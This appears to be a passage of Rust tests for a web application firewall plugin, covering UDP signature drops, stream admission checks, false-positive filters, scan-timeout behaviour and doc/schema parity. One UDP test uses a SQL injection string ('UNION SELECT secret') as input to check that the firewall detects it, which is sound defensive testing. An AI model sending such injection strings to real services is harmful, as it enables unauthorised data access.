async fn admitted_udp_session_still_drops_a_matching_datagram() {
    // The full lifecycle with default stream settings: admission first, then the
    // per-datagram policy. A clean datagram is forwarded and a signature match
    // is still dropped.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_for_transport(StreamFrontendTransport::Udp, BackendScheme::Udp);
    assert!(matches!(
        plugin.on_stream_connect(&mut sctx).await,
        PluginResult::Continue
    ));

    assert_eq!(
        plugin
            .on_udp_datagram(&udp_ctx(b"hello", StreamBytesKind::PlaintextWire))
            .await,
        UdpDatagramVerdict::Forward
    );
    assert_eq!(
        plugin
            .on_udp_datagram(&udp_ctx(
                b"id=1 UNION SELECT secret",
                StreamBytesKind::PlaintextWire
            ))
            .await,
        UdpDatagramVerdict::Drop
    );
}

#[tokio::test]
async fn tcp_missing_first_bytes_still_fails_closed() {
    // The TCP contract is unchanged: an inspectable TCP stream that produced no
    // opening bytes before the capture deadline still fails closed in enforce
    // mode when an enforce-action signature is configured.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_absent();

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("first_bytes_unavailable")
    );
}

// ── Issue #5121: stream enforce admission mirrors runtime reachability ──────

fn stream_only_waf(stream: serde_json::Value) -> Result<Waf, String> {
    waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": stream,
    }))
}

fn stream_signature() -> serde_json::Value {
    json!([{ "id": "STREAM-1", "pattern": "AUDIT_MARKER", "action": "enforce" }])
}

#[test]
fn enforce_admission_rejects_a_response_only_stream_policy() {
    // `inspect_response` is read INSIDE the datagram hook, after `inspect_udp`
    // has admitted it, so with both transports off no runtime hook can ever
    // apply the signature.
    let err = stream_only_waf(json!({
        "inspect_tcp": false,
        "inspect_udp": false,
        "inspect_response": true,
        "signatures": stream_signature(),
    }))
    .expect_err("a response-only stream policy has no reachable hook");
    assert!(
        err.contains("no enabled enforcement path"),
        "admission must name the reachability gate: {err}"
    );
}

#[test]
fn enforce_admission_accepts_every_reachable_stream_switch_combination() {
    for (inspect_tcp, inspect_udp, inspect_response) in [
        (true, true, false),
        (true, true, true),
        (true, false, false),
        (true, false, true),
        (false, true, false),
        (false, true, true),
    ] {
        assert!(
            stream_only_waf(json!({
                "inspect_tcp": inspect_tcp,
                "inspect_udp": inspect_udp,
                "inspect_response": inspect_response,
                "signatures": stream_signature(),
            }))
            .is_ok(),
            "tcp={inspect_tcp} udp={inspect_udp} response={inspect_response} is reachable"
        );
    }
    for inspect_response in [false, true] {
        assert!(
            stream_only_waf(json!({
                "inspect_tcp": false,
                "inspect_udp": false,
                "inspect_response": inspect_response,
                "signatures": stream_signature(),
            }))
            .is_err(),
            "no transport enabled is unreachable regardless of inspect_response"
        );
    }
}

#[test]
fn the_tls_shape_guard_still_admits_enforce_without_any_signature_hook() {
    assert!(
        stream_only_waf(json!({
            "tcp_require_tls": true,
            "inspect_tcp": false,
            "inspect_udp": false,
        }))
        .is_ok(),
        "tcp_require_tls is its own enforcement path"
    );
}

#[test]
fn monitor_mode_keeps_an_unreachable_stream_policy_constructible() {
    // Admission reachability is an `enforce`-mode gate; monitor semantics are
    // unchanged.
    assert!(
        Waf::new(&json!({
            "mode": "monitor",
            "include_default_rules": false,
            "stream": {
                "inspect_tcp": false,
                "inspect_udp": false,
                "inspect_response": true,
                "signatures": stream_signature(),
            },
        }))
        .is_ok()
    );
}

// ── Issue #5118: false-positive filters apply to non-UTF-8 body matches ─────

/// A request WAF whose single body rule carries `fp_filters`, or whose instance
/// carries `global_exemptions.fp_capture_filters`, depending on `global`.
fn fp_filtered_body_waf(global: bool, direction: &str) -> Waf {
    let mut rule = json!({
        "id": "CUSTOM-FP",
        "name": "audit marker",
        "category": "custom",
        "severity": "high",
        "target": direction,
        "match_kind": "contains",
        "pattern": "AUDIT_MARKER",
        "action": "enforce"
    });
    let mut config = json!({
        "mode": "enforce",
        "include_default_rules": false,
        "scan_budget_ms": 0,
        "inspect_binary_body": true,
        "response_inspection": true,
        "response_body_inspection": true,
    });
    if global {
        config["global_exemptions"] = json!({ "fp_capture_filters": ["allow-note"] });
    } else {
        rule["fp_filters"] = json!(["allow-note"]);
    }
    config["custom_rules"] = json!([rule]);
    Waf::new(&config).unwrap()
}

async fn scan_octet_stream_request(plugin: &Waf, body: &[u8]) -> PluginResult {
    let mut request = ctx("POST", "/fp");
    request
        .headers
        .insert("content-type".into(), "application/octet-stream".into());
    let headers = request.headers.clone();
    plugin
        .on_final_request_body_with_context(&mut request, &headers, body)
        .await
}

async fn scan_octet_stream_response(plugin: &Waf, body: &[u8]) -> PluginResult {
    let mut request = ctx("GET", "/fp");
    let headers = HashMap::from([(
        "content-type".to_string(),
        "application/octet-stream".to_string(),
    )]);
    plugin
        .finalize_client_visible_response_body(&mut request, 200, &headers, body)
        .await
}

/// The same bytes with one trailing non-UTF-8 byte must be filtered exactly as
/// the valid-UTF-8 form is: the byte-match path used to record the hit without
/// consulting either filter set.
#[tokio::test]
async fn per_rule_fp_filters_suppress_a_non_utf8_request_body_match() {
    let plugin = fp_filtered_body_waf(false, "body_text");

    assert!(matches!(
        scan_octet_stream_request(&plugin, b"AUDIT_MARKER allow-note").await,
        PluginResult::Continue
    ));
    assert!(
        matches!(
            scan_octet_stream_request(&plugin, b"AUDIT_MARKER allow-note\xff").await,
            PluginResult::Continue
        ),
        "a single non-UTF-8 byte must not bypass the configured fp_filter"
    );
}

#[tokio::test]
async fn global_fp_capture_filters_suppress_a_non_utf8_request_body_match() {
    let plugin = fp_filtered_body_waf(true, "body_text");

    assert!(matches!(
        scan_octet_stream_request(&plugin, b"AUDIT_MARKER allow-note").await,
        PluginResult::Continue
    ));
    assert!(matches!(
        scan_octet_stream_request(&plugin, b"AUDIT_MARKER allow-note\xff").await,
        PluginResult::Continue
    ));
}

#[tokio::test]
async fn per_rule_fp_filters_suppress_a_non_utf8_response_body_match() {
    let plugin = fp_filtered_body_waf(false, "response_body");

    assert!(matches!(
        scan_octet_stream_response(&plugin, b"AUDIT_MARKER allow-note").await,
        PluginResult::Continue
    ));
    assert!(matches!(
        scan_octet_stream_response(&plugin, b"AUDIT_MARKER allow-note\xff").await,
        PluginResult::Continue
    ));
}

#[tokio::test]
async fn global_fp_capture_filters_suppress_a_non_utf8_response_body_match() {
    let plugin = fp_filtered_body_waf(true, "response_body");

    assert!(matches!(
        scan_octet_stream_response(&plugin, b"AUDIT_MARKER allow-note\xff").await,
        PluginResult::Continue
    ));
}

/// Filtering must stay precise: a body that does NOT satisfy the filter is
/// still enforced, with or without a non-UTF-8 byte.
#[tokio::test]
async fn a_filter_miss_still_enforces_a_non_utf8_body_match() {
    for global in [false, true] {
        let plugin = fp_filtered_body_waf(global, "body_text");
        assert!(
            matches!(
                scan_octet_stream_request(&plugin, b"AUDIT_MARKER").await,
                PluginResult::Reject { .. }
            ),
            "utf-8 filter miss must still block (global={global})"
        );
        assert!(
            matches!(
                scan_octet_stream_request(&plugin, b"AUDIT_MARKER\xff").await,
                PluginResult::Reject { .. }
            ),
            "non-utf-8 filter miss must still block (global={global})"
        );
    }
}

// ── GHSA-v8p4-f3c9-g3w4: size-only response postures claim origin decoding ──

const ORIGIN_ENCODED_RESPONSE_METADATA_KEY: &str = "ferrum:origin_encoded_response";

/// A response policy whose ONLY blocking disposition is the strict size cap:
/// globally enforcing, one monitor-only response-body rule, and
/// `on_body_too_large: block`. Nothing here can refuse a response except the
/// cap — which is exactly why the cap must be measured against plaintext.
fn size_only_enforcing_response_waf(mode: &str) -> Waf {
    waf(json!({
        "mode": mode,
        "include_default_rules": false,
        "scan_budget_ms": 0,
        "response_inspection": true,
        "response_body_inspection": true,
        "on_body_too_large": "block",
        "max_scan_bytes": 64,
        "custom_rules": [{
            "id": "CUSTOM-RESP-SIZE-ONLY",
            "name": "observed response payload",
            "category": "custom",
            "severity": "high",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": "ferrum-observed-token",
            "action": "monitor"
        }]
    }))
    .unwrap()
}

fn origin_encoded_ctx() -> RequestContext {
    let mut request = ctx("GET", "/report");
    request.metadata.insert(
        ORIGIN_ENCODED_RESPONSE_METADATA_KEY.to_string(),
        "zstd".to_string(),
    );
    request
}

#[test]
fn a_size_only_enforcing_response_policy_claims_the_decoded_representation() {
    let plugin = size_only_enforcing_response_waf("enforce");
    let request = origin_encoded_ctx();

    assert!(
        plugin.may_enforce_response_body_policy(&request),
        "the pre-content-type over-approximation must include the strict size cap"
    );
    assert!(
        plugin.enforces_response_body_policy(&request, Some("text/plain"), &[]),
        "an origin-encoded response must be decoded before max_scan_bytes is measured"
    );
}

#[test]
fn a_monitor_mode_size_policy_does_not_claim_the_decoded_representation() {
    // `on_body_too_large: block` only blocks while globally enforcing, so a
    // monitor instance still loses an observation rather than the response.
    let plugin = size_only_enforcing_response_waf("monitor");
    let request = origin_encoded_ctx();

    assert!(!plugin.may_enforce_response_body_policy(&request));
    assert!(!plugin.enforces_response_body_policy(&request, Some("text/plain"), &[]));
}

#[test]
fn an_identity_coded_response_is_never_claimed_by_the_size_policy() {
    // No origin coding stamp: the buffered bytes are already the plaintext this
    // plugin scans, so claiming would only risk a needless 502.
    let plugin = size_only_enforcing_response_waf("enforce");
    let request = ctx("GET", "/report");

    assert!(!plugin.enforces_response_body_policy(&request, Some("text/plain"), &[]));
}

#[test]
fn request_and_response_size_only_claims_agree() {
    // The request side has claimed a size-only enforcing posture since #4006;
    // this pins the two directions to the same rule.
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "scan_budget_ms": 0,
        "on_body_too_large": "block",
        "max_scan_bytes": 64,
        "custom_rules": [{
            "id": "CUSTOM-REQ-SIZE-ONLY",
            "name": "observed request payload",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": "ferrum-observed-token",
            "action": "monitor"
        }]
    }))
    .unwrap();
    let mut request = ctx("POST", "/upload");
    request
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = request.headers.clone();

    assert!(
        plugin.enforces_final_request_body_policy(&request, &headers, &[]),
        "the request side already claims a size-only enforcing posture"
    );
}

// ── Issue #5120: the main plugin reference states the real lifecycle ────────

/// The canonical WAF reference, `docs/waf.md`. `docs/plugins.md` keeps only a
/// summary that links here, so the summary block and parameter table pinned
/// below live in this page.
fn waf_plugins_doc_section() -> &'static str {
    include_str!("../../../docs/waf.md")
}

/// `docs/plugins.md` is the reference most operators read first; its WAF
/// summary listed only the compatibility response hook and the HTTP-family
/// protocols, so the actual ordering contract was unrecoverable from it. The
/// execution-order table is already parity-checked against
/// `BUILTIN_PLUGIN_PARITY_META`; this pins the main reference to the same
/// source of truth.
#[test]
fn waf_main_reference_summary_matches_the_parity_registry() {
    use ferrum_edge::plugins::builtin_plugin_parity_meta;

    let meta = builtin_plugin_parity_meta("waf").expect("waf parity meta");
    let section = waf_plugins_doc_section();

    // Each summary line is a bold label whose value may wrap across lines; the
    // value ends at the next bold label or the end of its paragraph, whichever
    // comes first, so a following paragraph cannot make an assertion vacuous.
    let field = |label: &str| -> String {
        let rest = section
            .split(label)
            .nth(1)
            .unwrap_or_else(|| panic!("waf reference must carry {label}"));
        let end = [rest.find("\n**"), rest.find("\n\n")]
            .into_iter()
            .flatten()
            .min()
            .unwrap_or(rest.len());
        rest[..end]
            .replace('\n', " ")
            .replace('`', "")
            .trim()
            .to_string()
    };

    assert_eq!(field("**Priority:**"), meta.priority.to_string());

    let documented: Vec<&str> = field("**Phase:**")
        .split(',')
        .map(str::trim)
        .filter(|phase| !phase.is_empty())
        .map(|phase| {
            meta.active_phases
                .split(',')
                .map(str::trim)
                .find(|known| *known == phase)
                .unwrap_or_else(|| panic!("undocumented phase in the main reference: {phase}"))
        })
        .collect();
    let expected: Vec<&str> = meta.active_phases.split(',').map(str::trim).collect();
    assert_eq!(
        documented, expected,
        "the main reference must list exactly the registry's active phases, in order"
    );

    // The protocol line is prose rather than a cell, so assert it names every
    // protocol the registry claims and marks the stream ones as conditional.
    let protocols = field("**Protocol:**").to_ascii_lowercase();
    for protocol in meta.matrix_protocols {
        let name = match protocol {
            ProxyProtocol::Http => "http",
            ProxyProtocol::Grpc => "grpc",
            ProxyProtocol::WebSocket => "websocket",
            ProxyProtocol::Tcp => "tcp",
            ProxyProtocol::Udp => "udp",
        };
        assert!(
            protocols.contains(name),
            "the main reference protocol line must name {name}: {protocols}"
        );
    }
    assert!(
        protocols.contains("stream"),
        "TCP/UDP coverage is conditional on a stream block: {protocols}"
    );
}

/// The `stream` key is accepted by the constructor, so the main reference's
/// parameter table must carry it.
#[test]
fn waf_main_reference_parameter_table_documents_every_top_level_key() {
    let section = waf_plugins_doc_section();

    for key in [
        "mode",
        "default_rule_action",
        "paranoia_level",
        "request_inspection",
        "request_body_inspection",
        "response_inspection",
        "response_body_inspection",
        "log_to_metadata",
        "log_to_stdout",
        "scan_budget_ms",
        "max_scan_bytes",
        "on_scan_timeout",
        "on_body_too_large",
        "include_default_rules",
        "disabled_default_rules",
        "rule_modes",
        "rule_overrides",
        "custom_rules",
        "scoring",
        "global_exemptions",
        "body_methods",
        "body_content_types",
        "inspect_multipart",
        "inspect_binary_body",
        "disallowed_methods",
        "reject_status_code",
        "reject_content_type",
        "reject_body",
        "stream",
    ] {
        assert!(
            section.contains(&format!("| `{key}` |")),
            "the waf parameter table must document `{key}`"
        );
    }
}

// ── Issue #5119: published schema and constructor admission agree ───────────

/// One shared fixture matrix driven through BOTH validators.
///
/// Every case is a complete plugin config that is representable in JSON Schema:
/// bounds, nullability, action aliases, required-field conditions, and
/// non-empty identifiers. Deliberately excluded are the semantic checks a
/// document schema cannot express — regex/CIDR syntax, rule-id resolution, and
/// `mode: enforce` enforcement REACHABILITY — so every case here fixes
/// `mode: monitor` and the constructor is the source of truth for the rest.
#[test]
fn waf_config_schema_and_constructor_admission_agree() {
    use serde_json::Value as JsonValue;

    let spec: JsonValue =
        serde_yaml::from_str(include_str!("../../../openapi.yaml")).expect("openapi.yaml parses");
    let root = json!({
        "$schema": "https://json-schema.org/draft/2020-12/schema",
        "$ref": "#/components/schemas/WafPluginConfig",
        "components": spec["components"].clone()
    });
    let validator = jsonschema::draft202012::options()
        .build(&root)
        .expect("WafPluginConfig schema compiles");

    let body_rule = |extra: JsonValue| -> JsonValue {
        let mut rule = json!({
            "id": "CUSTOM-MATRIX",
            "category": "custom",
            "target": "body_text"
        });
        for (key, value) in extra.as_object().expect("rule overlay is an object") {
            rule[key.as_str()] = value.clone();
        }
        json!({ "mode": "monitor", "custom_rules": [rule] })
    };

    let cases: Vec<JsonValue> = vec![
        // Baseline and explicit-null defaults.
        json!({ "mode": "monitor" }),
        json!({ "mode": "monitor", "max_scan_bytes": null }),
        json!({ "mode": "monitor", "scoring": null }),
        json!({ "mode": "monitor", "stream": null }),
        json!({ "mode": "monitor", "global_exemptions": null }),
        json!({ "mode": "monitor", "on_body_too_large": null }),
        // Numeric bounds.
        json!({ "mode": "monitor", "max_scan_bytes": 0 }),
        json!({ "mode": "monitor", "scan_budget_ms": -1 }),
        json!({ "mode": "monitor", "paranoia_level": 5 }),
        json!({ "mode": "monitor", "paranoia_level": 0 }),
        json!({ "mode": "monitor", "reject_status_code": 600 }),
        json!({ "mode": "monitor", "scoring": { "block_threshold": 0 } }),
        json!({ "mode": "monitor", "scoring": { "block_threshold": 4294967296u64 } }),
        json!({ "mode": "monitor", "scoring": { "enabled": false, "block_threshold": 0 } }),
        // Runtime action aliases.
        json!({ "mode": "monitor", "default_rule_action": "block" }),
        json!({ "mode": "monitor", "default_rule_action": "log" }),
        json!({ "mode": "monitor", "rule_modes": { "FE-XSS-001": "block" } }),
        json!({ "mode": "monitor", "rule_modes": { "FE-XSS-001": "nonsense" } }),
        // Non-empty identifiers and list elements.
        json!({ "mode": "monitor", "body_methods": [""] }),
        json!({ "mode": "monitor", "disabled_default_rules": [""] }),
        json!({ "mode": "monitor", "reject_content_type": "" }),
        // Per-rule overrides.
        json!({ "mode": "monitor", "rule_overrides": { "FE-XSS-001": { "paranoia_min": 5 } } }),
        json!({ "mode": "monitor", "rule_overrides": { "FE-XSS-001": { "score": 4294967296u64 } } }),
        json!({ "mode": "monitor", "rule_overrides": { "FE-XSS-001": { "action": "block" } } }),
        // Field exclusions must name at least one field.
        json!({ "mode": "monitor", "rule_overrides": { "FE-XSS-001": { "exclude": null } } }),
        json!({ "mode": "monitor", "rule_overrides": { "FE-XSS-001": { "exclude": {} } } }),
        json!({
            "mode": "monitor",
            "rule_overrides": { "FE-XSS-001": { "exclude": { "query_params": [] } } }
        }),
        json!({
            "mode": "monitor",
            "rule_overrides": { "FE-XSS-001": { "exclude": { "query_params": null } } }
        }),
        json!({
            "mode": "monitor",
            "rule_overrides": {
                "FE-XSS-001": { "exclude": { "query_params": ["html"], "cookies": [] } }
            }
        }),
        // Rule pattern / match_kind / target conditions.
        body_rule(json!({})),
        body_rule(json!({ "pattern": "needle" })),
        body_rule(json!({ "id": "", "pattern": "needle" })),
        body_rule(json!({ "match_kind": "luhn" })),
        body_rule(json!({ "match_kind": "luhn", "target": "response_body" })),
        body_rule(json!({ "match_kind": "luhn", "target": "header_values" })),
        body_rule(json!({ "match_kind": "luhn", "target": "url_path" })),
        body_rule(json!({ "pattern": "needle", "score": 4294967296u64 })),
        body_rule(json!({ "pattern": "needle", "action": "reject" })),
        body_rule(json!({ "pattern": "needle", "fp_filters": [""] })),
        // Stream signatures.
        json!({
            "mode": "monitor",
            "stream": { "signatures": [{ "id": "S", "pattern": "marker" }] }
        }),
        json!({
            "mode": "monitor",
            "stream": { "signatures": [{ "id": "S", "pattern": "marker", "severity": null }] }
        }),
        json!({ "mode": "monitor", "stream": { "signatures": [{ "id": "S" }] } }),
        json!({
            "mode": "monitor",
            "stream": { "signatures": [{ "id": "", "pattern": "marker" }] }
        }),
    ];

    for case in cases {
        let schema_ok = validator.validate(&case).is_ok();
        let runtime = Waf::new(&case);
        let runtime_ok = runtime.is_ok();
        assert_eq!(
            schema_ok,
            runtime_ok,
            "schema valid={schema_ok}, constructor={:?}, config={case}",
            runtime.err()
        );
    }
}

// ── Issue #5528: the scan budget is post-hoc; `on_scan_timeout` decides only
// a clean-but-late scan ───────────────────────────────────────────────────

/// A clean body large enough that normalizing and scanning it cannot finish
/// inside a 1 ms budget — the same size/budget pair the WebSocket message tests
/// rely on, which share this wrapper.
///
/// Exactly `max_scan_bytes` (the default), so `on_body_too_large` never
/// participates in these cases and the whole body is scanned. Every config
/// below sets `include_default_rules: false`, so the only rules that could
/// match are the ones each case declares and the filler is provably clean.
fn over_budget_clean_body() -> Vec<u8> {
    vec![b'a'; 1_048_576]
}

/// Token the custom rules below match on. No built-in rule matches it, so a
/// recorded hit can only come from the configured rule under test.
const TIMEOUT_TOKEN: &str = "ferrum-prohibited-token";

/// `scan_budget_ms: 1` with an enforcing request-body rule, on the DEFAULT
/// `on_scan_timeout` (`log_and_allow`).
fn enforcing_body_rule_over_budget() -> serde_json::Value {
    json!({
        "mode": "enforce",
        "scan_budget_ms": 1,
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-TIMEOUT-REQ",
            "name": "prohibited request token",
            "category": "custom",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": TIMEOUT_TOKEN,
            "action": "enforce"
        }]
    })
}

/// The same instance under the opt-in strict-latency posture.
fn fail_closed_body_rule_over_budget() -> serde_json::Value {
    let mut config = enforcing_body_rule_over_budget();
    config["on_scan_timeout"] = json!("fail_closed");
    config
}

/// A body scan is never skipped, whatever the budget did before it started.
///
/// The wrapper used to bail out before the scan when the scheduler alone had
/// burned `scan_budget_ms` across its `yield_now()`, which discarded the hits
/// an enforcing rule would have produced. The budget is post-hoc only now, so
/// this rejects on every machine regardless of how the deadline lands — and on
/// the fail-open default, where only the hit itself can reject.
#[tokio::test]
async fn an_exhausted_scan_budget_never_skips_the_request_body_scan() {
    let plugin = waf(enforcing_body_rule_over_budget()).unwrap();
    let mut body = over_budget_clean_body();
    body.truncate(body.len() - TIMEOUT_TOKEN.len());
    body.extend_from_slice(TIMEOUT_TOKEN.as_bytes());

    let (result, ctx) = scan_body_with_content_type(&plugin, "text/plain", &body).await;

    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "an enforcing hit found by an over-budget scan must still reject"
    );
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-TIMEOUT-REQ"),
        "the hits of an over-budget scan must survive the deadline"
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("rule"),
        "the rule decided this request, not the deadline"
    );
}

/// The default disposition is unchanged by issue #5528. A body the WAF scanned
/// end to end and found clean is forwarded with a record of the missed
/// deadline: the budget is a latency signal, not a coverage gap.
#[tokio::test]
async fn an_over_budget_clean_request_body_is_forwarded_by_default() {
    let plugin = waf(enforcing_body_rule_over_budget()).unwrap();

    let (result, ctx) =
        scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

    assert!(
        matches!(result, PluginResult::Continue),
        "the default on_scan_timeout must not reject a fully scanned clean body"
    );
    assert_eq!(
        ctx.metadata.get("waf.scan_timed_out").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        None
    );
}

/// The opt-in `fail_closed` posture rejects a clean-but-late request body when
/// the governed direction carries an enforcing body policy.
#[tokio::test]
async fn an_over_budget_clean_request_body_is_rejected_under_fail_closed() {
    let plugin = waf(fail_closed_body_rule_over_budget()).unwrap();

    let (result, ctx) =
        scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "fail_closed must reject under an enforcing body policy"
    );
    assert_eq!(
        ctx.metadata.get("waf.scan_timed_out").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("scan_timeout"),
        "the block must name the timeout rather than a rule"
    );
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        None,
        "nothing matched: the deadline, not a rule, decided this request"
    );
}

/// Monitor-only policy keeps the observational posture even under
/// `fail_closed`: a slow scan is recorded and forwarded, never blocked.
#[tokio::test]
async fn an_over_budget_clean_request_body_is_allowed_under_monitor_only_policy() {
    let mut config = fail_closed_body_rule_over_budget();
    config["mode"] = json!("monitor");
    let plugin = waf(config).unwrap();

    let (result, ctx) =
        scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_timed_out").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        None
    );
}

/// `fail_closed` is scoped to the governed DIRECTION, not to the global mode: a
/// globally enforcing WAF whose only enforcing rule reads the URL path forwards
/// a slow request body, because a hit in that body could not have blocked it
/// either.
#[tokio::test]
async fn an_over_budget_clean_request_body_is_allowed_when_only_another_target_enforces() {
    let plugin = waf(json!({
        "mode": "enforce",
        "scan_budget_ms": 1,
        "on_scan_timeout": "fail_closed",
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-TIMEOUT-PATH",
                "name": "prohibited path",
                "category": "custom",
                "target": "url_path",
                "match_kind": "contains",
                "pattern": "/forbidden-path",
                "action": "enforce"
            },
            {
                "id": "CUSTOM-TIMEOUT-BODY-MONITOR",
                "name": "monitored request token",
                "category": "custom",
                "target": "body_text",
                "match_kind": "contains",
                "pattern": TIMEOUT_TOKEN,
                "action": "monitor"
            }
        ]
    }))
    .unwrap();

    let (result, ctx) =
        scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_timed_out").map(String::as_str),
        Some("true")
    );
}

/// `fail_closed` resolves the question through `request_body_policy_enforces`,
/// not `has_enforcing_body_policy` alone: while globally enforcing,
/// `on_body_too_large: block` is itself a blocking body disposition even when
/// every applicable body rule is monitor-only. The WebSocket session policy
/// mirrors this exact case in
/// `scan_timeout_closes_a_monitor_only_session_under_a_strict_size_cap`.
#[tokio::test]
async fn an_over_budget_clean_request_body_is_rejected_under_a_strict_size_cap() {
    let plugin = waf(json!({
        "mode": "enforce",
        "scan_budget_ms": 1,
        "on_scan_timeout": "fail_closed",
        "on_body_too_large": "block",
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-TIMEOUT-BODY-MONITOR",
            "name": "monitored request token",
            "category": "custom",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": TIMEOUT_TOKEN,
            "action": "monitor"
        }]
    }))
    .unwrap();

    let (result, ctx) =
        scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "a strict size cap is a blocking body disposition on its own"
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("scan_timeout")
    );
}

/// `allow` and `log_and_allow` forward a clean over-budget body. Both still
/// record `waf.scan_timed_out`; only the sampled warning is suppressed under
/// `allow`.
#[tokio::test]
async fn explicit_timeout_opt_outs_forward_an_over_budget_clean_request_body() {
    for action in ["allow", "log_and_allow"] {
        let mut config = enforcing_body_rule_over_budget();
        config["on_scan_timeout"] = json!(action);
        let plugin = waf(config).unwrap();

        let (result, ctx) =
            scan_body_with_content_type(&plugin, "text/plain", &over_budget_clean_body()).await;

        assert!(
            matches!(result, PluginResult::Continue),
            "on_scan_timeout={action} must forward a clean over-budget body"
        );
        assert_eq!(
            ctx.metadata.get("waf.scan_timed_out").map(String::as_str),
            Some("true"),
            "on_scan_timeout={action}"
        );
    }
}

/// The response side follows the same table through its own enforcing
/// predicate.
#[tokio::test]
async fn an_over_budget_clean_response_body_is_rejected_under_fail_closed() {
    let plugin = waf(json!({
        "mode": "enforce",
        "scan_budget_ms": 1,
        "on_scan_timeout": "fail_closed",
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-TIMEOUT-RESP",
            "name": "prohibited response token",
            "category": "custom",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": TIMEOUT_TOKEN,
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut resp_ctx = ctx("GET", "/download");
    let response_headers = HashMap::from([("content-type".to_string(), "text/plain".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(
            &mut resp_ctx,
            200,
            &response_headers,
            &over_budget_clean_body(),
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        resp_ctx
            .metadata
            .get("waf.scan_timed_out")
            .map(String::as_str),
        Some("true")
    );
    assert_eq!(
        resp_ctx
            .metadata
            .get("waf.block_reason")
            .map(String::as_str),
        Some("scan_timeout")
    );
}

#[test]
fn on_scan_timeout_accepts_fail_closed_and_rejects_unknown_values() {
    let accepted = Waf::new(&json!({ "mode": "monitor", "on_scan_timeout": "fail_closed" }));
    assert!(accepted.is_ok());

    // The pre-rename spelling is not an alias: the build-out policy keeps no
    // compatibility shims for renamed config values.
    let rejected = Waf::new(&json!({ "mode": "monitor", "on_scan_timeout": "enforce_aware" }));
    let error = rejected.unwrap_err();
    assert!(
        error.contains("fail_closed") && error.contains("log_and_allow"),
        "unknown on_scan_timeout value must name the supported set, got: {error}"
    );
}

/// `on_scan_timeout` is a security-relevant default, so the published schema
/// must agree with the runtime parser on the accepted set, its order, the
/// default, and nullability.
#[test]
fn on_scan_timeout_openapi_runtime_parity() {
    use serde_json::Value as JsonValue;

    let spec: JsonValue =
        serde_yaml::from_str(include_str!("../../../openapi.yaml")).expect("openapi.yaml parses");
    let schema = spec
        .pointer("/components/schemas/WafPluginConfig/properties/on_scan_timeout")
        .expect("WafPluginConfig.on_scan_timeout schema");

    assert_eq!(
        schema["default"], "log_and_allow",
        "a fully scanned clean body must not start rejecting on a latency budget"
    );
    let members = schema["enum"].as_array().expect("on_scan_timeout enum");
    assert!(
        members.iter().any(JsonValue::is_null),
        "nullable enum must admit an explicit null"
    );
    let documented: Vec<&str> = members.iter().filter_map(JsonValue::as_str).collect();
    assert_eq!(
        documented,
        vec!["allow", "block", "fail_closed", "log_and_allow"]
    );
    for value in &documented {
        assert!(
            Waf::new(&json!({ "mode": "monitor", "on_scan_timeout": value })).is_ok(),
            "runtime must accept documented on_scan_timeout value {value}"
        );
    }
    assert!(
        Waf::new(&json!({ "mode": "monitor", "on_scan_timeout": null })).is_ok(),
        "runtime must accept an explicit null as the documented default"
    );
}

/// GHSA-rxwj-x6c6-f4j5: `global_exemptions.consumers` names mapped Consumers.
/// In a multi-auth route (`key_auth` for the internal scanner Consumer,
/// `jwks_auth` / `ldap_auth` / ... for end users), an external principal who
/// registers the scanner's username is still scanned.
#[tokio::test]
async fn global_consumer_exemption_does_not_exempt_external_identity_with_same_name() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "global_exemptions": { "consumers": ["security-scanner"] },
        "custom_rules": [{
            "id": "CUSTOM-SCANNER-QUERY",
            "name": "query marker",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "action": "enforce"
        }]
    }))
    .unwrap();

